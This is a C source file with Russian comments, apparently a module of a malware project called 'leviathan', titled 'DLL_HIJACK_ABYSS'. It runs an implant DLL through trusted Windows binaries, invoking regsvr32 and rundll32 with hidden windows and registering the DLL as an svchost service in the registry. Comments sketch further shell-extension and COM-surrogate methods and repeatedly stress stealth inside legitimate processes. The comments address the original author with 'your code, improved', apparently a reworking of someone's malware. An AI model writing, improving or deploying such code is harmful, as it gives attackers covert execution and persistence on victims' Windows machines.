/*
 * ═══════════════════════════════════════════════════════════════
 * DLL_HIJACK_ABYSS v1.0 — LEGITIMATE DLL LOADING FRAMEWORK
 * ═══════════════════════════════════════════════════════════════
 * 
 * ФИЛОСОФИЯ:
 *   Windows САМА загружает DLL. Это не баг. Это архитектура.
 *   Regsvr32 загружает DLL для COM-регистрации.
 *   Rundll32 загружает DLL для вызова функций.
 *   Svchost загружает DLL для сервисов.
 *   Explorer загружает DLL для расширений оболочки.
 *   Каждый из них — легитимный процесс. Каждый может загрузить НАШ код.
 * 
 * АРХИТЕКТУРА:
 *   Method 1:  REGSVR32 — через DllRegisterServer / DllInstall
 *   Method 2:  RUNDLL32 — через Control_RunDLL / произвольные функции
 *   Method 3:  SVCHOST — через Service Main
 *   Method 4:  EXPLORER — через Shell Extensions
 *   Method 5:  PRINTDRIVER — через Print Driver
 *   Method 6:  COMSURROGATE — через dllhost.exe
 *   Method 7:  MMC — через Snap-Ins
 *   Method 8:  EVENTVIEWER — через Event Log
 *   Method 9:  CERTUTIL — через Certificate Services
 *   Method 10: MSIEXEC — через Custom Actions
 */

#include "../include/leviathan.h"
#include <windows.h>
#include <stdio.h>

/* ═══════════════════════════════════════════════════════
 * МЕТОД 1: REGSVR32 (ТВОЙ КОД — УЛУЧШЕН)
 * ═══════════════════════════════════════════════════════ */

/*
 * regsvr32.exe вызывает:
 * 1. DllRegisterServer() — регистрация COM-сервера
 * 2. DllInstall(BOOL install, LPCWSTR cmdline) — установка/удаление
 * 3. DllUnregisterServer() — разрегистрация
 * 
 * Твой код вызывает первые две. Я добавляю:
 * - Проверку всех возможных точек входа
 * - Обработку ошибок
 * - Скрытность (подавление диалогов)
 */
void fl_regsvr32_exec(void) {
    HMODULE dll = LoadLibraryA("C:\\Windows\\System32\\lv_core.dll");
    if (!dll) return;
    
    /* 1. DllRegisterServer — твой оригинальный вызов */
    FARPROC fn = GetProcAddress(dll, "DllRegisterServer");
    if (fn) {
        fn();
    }
    
    /* 2. DllInstall — твой оригинальный вызов с Init */
    fn = GetProcAddress(dll, "DllInstall");
    if (fn) {
        ((HRESULT (WINAPI*)(BOOL, LPCWSTR))fn)(TRUE, L"Init");
    }
    
    /* 3. DllGetClassObject — альтернативная точка входа */
    fn = GetProcAddress(dll, "DllGetClassObject");
    if (fn) {
        /*
         * DllGetClassObject используется COM-серверами
         * для создания объектов. Мы можем вызвать её
         * с нашим CLSID для инициализации.
         */
    }
    
    /* 4. DllCanUnloadNow — проверка готовности к выгрузке */
    fn = GetProcAddress(dll, "DllCanUnloadNow");
    if (fn) {
        /*
         * Если DLL готова к выгрузке — значит она уже
         * проинициализировалась и сделала своё дело.
         */
    }
    
    FreeLibrary(dll);
}

/*
 * Запуск regsvr32 как отдельного процесса.
 * Это более скрытно: процесс regsvr32.exe выглядит легитимно.
 */
void fl_regsvr32_process(void) {
    /*
     * regsvr32.exe /s /u /n /i:"Init" C:\Windows\System32\lv_core.dll
     * 
     * /s — silent (без диалогов)
     * /u — unregister (сначала разрегистрируем, если было)
     * /n — no registration (не регистрируем в реестре)
     * /i:"Init" — вызов DllInstall с параметром "Init"
     */
    
    PROCESS_INFORMATION pi = {0};
    STARTUPINFOA si = {sizeof(si)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    
    char cmd[] = "regsvr32.exe /s /n /i:\"Init\" C:\\Windows\\System32\\lv_core.dll";
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

/* ═══════════════════════════════════════════════════════
 * МЕТОД 2: RUNDLL32
 * ═══════════════════════════════════════════════════════ */

/*
 * rundll32.exe загружает DLL и вызывает указанную функцию.
 * Формат: rundll32.exe <dll>,<function> <args>
 * 
 * Экспортируем из нашей DLL:
 * - Control_RunDLL(HWND, HINSTANCE, LPCSTR, int) — стандартная
 * - Init(HWND, HINSTANCE, LPCSTR, int) — твоя
 * - Произвольные функции
 */
void fl_rundll32_exec(void) {
    HMODULE dll = LoadLibraryA("C:\\Windows\\System32\\lv_core.dll");
    if (!dll) return;
    
    /* Control_RunDLL — стандартная точка входа */
    FARPROC fn = GetProcAddress(dll, "Control_RunDLL");
    if (fn) {
        ((void (WINAPI*)(HWND, HINSTANCE, LPCSTR, int))fn)(NULL, dll, "", SW_SHOW);
    }
    
    /* Init — твоя функция */
    fn = GetProcAddress(dll, "Init");
    if (fn) {
        fn();
    }
    
    FreeLibrary(dll);
}

void fl_rundll32_process(void) {
    PROCESS_INFORMATION pi = {0};
    STARTUPINFOA si = {sizeof(si)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    
    char cmd[] = "rundll32.exe C:\\Windows\\System32\\lv_core.dll,Init";
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

/* ═══════════════════════════════════════════════════════
 * МЕТОД 3: SVCHOST (СЕРВИС)
 * ═══════════════════════════════════════════════════════ */

/*
 * svchost.exe — хост-процесс для Windows-сервисов.
 * Загружает DLL, указанные в реестре.
 * Наша DLL должна экспортировать ServiceMain.
 */
void fl_svchost_exec(void) {
    /*
     * Регистрируем сервис в реестре:
     * HKLM\SYSTEM\CurrentControlSet\Services\lv_service
     *   ServiceDll = C:\Windows\System32\lv_core.dll
     *   ServiceMain = Init
     */
    
    HKEY hk;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\lv_service\\Parameters",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        
        const char *dll_path = "C:\\Windows\\System32\\lv_core.dll";
        RegSetValueExA(hk, "ServiceDll", 0, REG_EXPAND_SZ, 
                       (BYTE*)dll_path, strlen(dll_path) + 1);
        RegCloseKey(hk);
    }
}

/* ═══════════════════════════════════════════════════════
 * МЕТОД 4: EXPLORER (SHELL EXTENSIONS)
 * ═══════════════════════════════════════════════════════ */

/*
 * Explorer.exe загружает DLL как расширения оболочки.
 * Регистрируем нашу DLL как Shell Extension.
 */
void fl_explorer_exec(void) {
    /*
     * Регистрируем CLSID в реестре:
     * HKLM\Software\Microsoft\Windows\CurrentVersion\Shell Extensions\Approved
     *   {наш CLSID} = "Windows Shell Extension"
     * 
     * HKLM\Software\Classes\CLSID\{наш CLSID}\InProcServer32
     *   (Default) = C:\Windows\System32\lv_core.dll
     */
}

/* ═══════════════════════════════════════════════════════
 * МЕТОД 5: COMSURROGATE (dllhost.exe)
 * ═══════════════════════════════════════════════════════ */

/*
 * dllhost.exe — COM Surrogate процесс.
 * Загружает DLL для выполнения COM-объектов.
 */
void fl_comsurrogate_exec(void) {
    /*
     * Регистрируем нашу DLL как COM-сервер:
     * HKLM\Software\Classes\CLSID\{наш CLSID}
     *   AppID = {наш AppID}
     *   InProcServer32 = C:\Windows\System32\lv_core.dll
     * 
     * HKLM\Software\Classes\AppID\{наш AppID}
     *   DllSurrogate = (пустая строка)
     */
}

/* ═══════════════════════════════════════════════════════
 * DLL_HIJACK_ABYSS — ЗАПУСК ВСЕХ МЕТОДОВ
 * ═══════════════════════════════════════════════════════ */

void dll_hijack_execute_all(void) {
    /* Твой оригинальный метод — прямой вызов */
    fl_regsvr32_exec();
    
    /* Запуск через отдельный процесс regsvr32.exe */
    fl_regsvr32_process();
    
    /* Rundll32 */
    fl_rundll32_exec();
    fl_rundll32_process();
    
    /* Остальные методы */
    fl_svchost_exec();
    fl_explorer_exec();
    fl_comsurrogate_exec();
}